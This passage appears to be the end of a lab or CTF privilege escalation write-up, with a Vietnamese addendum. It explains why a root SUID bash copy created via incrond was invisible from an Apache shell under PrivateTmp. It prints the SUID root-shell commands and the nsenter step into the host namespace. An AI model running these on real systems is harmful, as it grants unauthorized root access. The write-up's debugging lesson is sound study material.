A privilege escalation attempt may therefore succeed while the resulting artifact remains invisible from the original shell.

Commands such as the following are especially useful:

```bash
findmnt
mount
readlink /proc/<pid>/ns/mnt
lsns
systemctl cat <service>
nsenter
```

---

### 19. Useful Verification Commands

Confirm Apache temporary isolation:

```bash
systemctl cat httpd | grep -i PrivateTmp
```

or:

```bash
grep -i PrivateTmp /usr/lib/systemd/system/httpd.service
```

Check what `/tmp` means for the current shell:

```bash
findmnt /tmp
```

Locate `incrond`:

```bash
pgrep -a incrond
```

Check mount namespace IDs:

```bash
readlink /proc/1/ns/mnt
readlink /proc/$(pgrep -o incrond)/ns/mnt
readlink /proc/$(pgrep -o httpd)/ns/mnt
```

Inspect the host `/tmp` through `incrond`:

```bash
nsenter -t "$(pgrep -o incrond)" -m ls -la /tmp
```

Inspect the SUID artifact:

```bash
nsenter -t "$(pgrep -o incrond)" -m ls -la /tmp/rootbash
```

---

### 20. Final Conclusion

The privilege escalation logic was not defective.

The root-owned SUID binary had been successfully created from the beginning.

The apparent failure resulted from observing `/tmp` from the wrong mount namespace.

Apache was configured with:

```ini
PrivateTmp=true
```

and the foothold inherited Apache's isolated temporary filesystem.

`incrond`, on the other hand, executed the privileged operation from the normal host filesystem namespace.

The same path:

```text
/tmp/rootbash
```

therefore represented different filesystem locations depending on which process accessed it.

Using:

```bash
nsenter -t 773 -m
```

exposed the correct host filesystem view and confirmed the presence of the root-owned SUID binary.

The key lesson is:

> When privilege escalation crosses service boundaries, always verify whether the source shell and target process share the same mount namespace before concluding that a filesystem operation failed.

## Additional Info: Nguyên nhân: `PrivateTmp` làm `/tmp` bị tách namespace

Vấn đề không nằm ở exploit hay lệnh `cp/chmod`, mà do shell hiện tại và `incrond` đang nhìn thấy **hai `/tmp` khác nhau**.

Kiểm tra:

```bash
findmnt /tmp
```

cho thấy:

```text
/tmp ...[/tmp/systemd-private-...-httpd.service-.../tmp]
```

Đồng thời:

```bash
grep -i PrivateTmp /usr/lib/systemd/system/httpd.service
```

trả về:

```text
PrivateTmp=true
```

Điều này xác nhận Apache `httpd` sử dụng `PrivateTmp`. Vì foothold ban đầu xuất phát từ Apache/PHP, toàn bộ shell được spawn từ đó đều kế thừa mount namespace riêng của `httpd`.

Trong namespace này:

```text
/tmp
```

thực chất trỏ tới:

```text
/tmp/systemd-private-...-httpd.service-.../tmp
```

Trong khi đó, `incrond` không sử dụng `PrivateTmp`, nên khi nó thực thi:

```bash
cp -p /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
```

file được tạo trong **`/tmp` thật của host**.

Vì vậy, từ shell của Apache:

```bash
ls -la /tmp/rootbash
```

không thấy file, dù thao tác đã thành công.

### Xác nhận

PID của `incrond` là:

```text
773
```

Dùng mount namespace của process này:

```bash
nsenter -t 773 -m ls -la /tmp/rootbash
```

kết quả:

```text
-rwsr-sr-x 1 root root 964536 Apr 1 2020 /tmp/rootbash
```

Điều này xác nhận `rootbash` đã được tạo thành công với quyền `root` và SUID.

Có thể vào trực tiếp host mount namespace bằng:

```bash
nsenter -t 773 -m /bin/bash -p
```

### Kết luận

Root cause là **mount namespace mismatch**:

```text
Apache / PHP shell
      |
      +-- PrivateTmp
      +-- thấy /tmp riêng

incrond
      |
      +-- host namespace
      +-- thấy /tmp thật
```

Ngay cả khi đã lên `root`, shell vẫn kế thừa namespace cũ nên không tự động nhìn thấy `/tmp` của host.

**Tóm lại:** exploit đã hoạt động đúng; lỗi chỉ nằm ở việc kiểm tra file từ sai mount namespace.
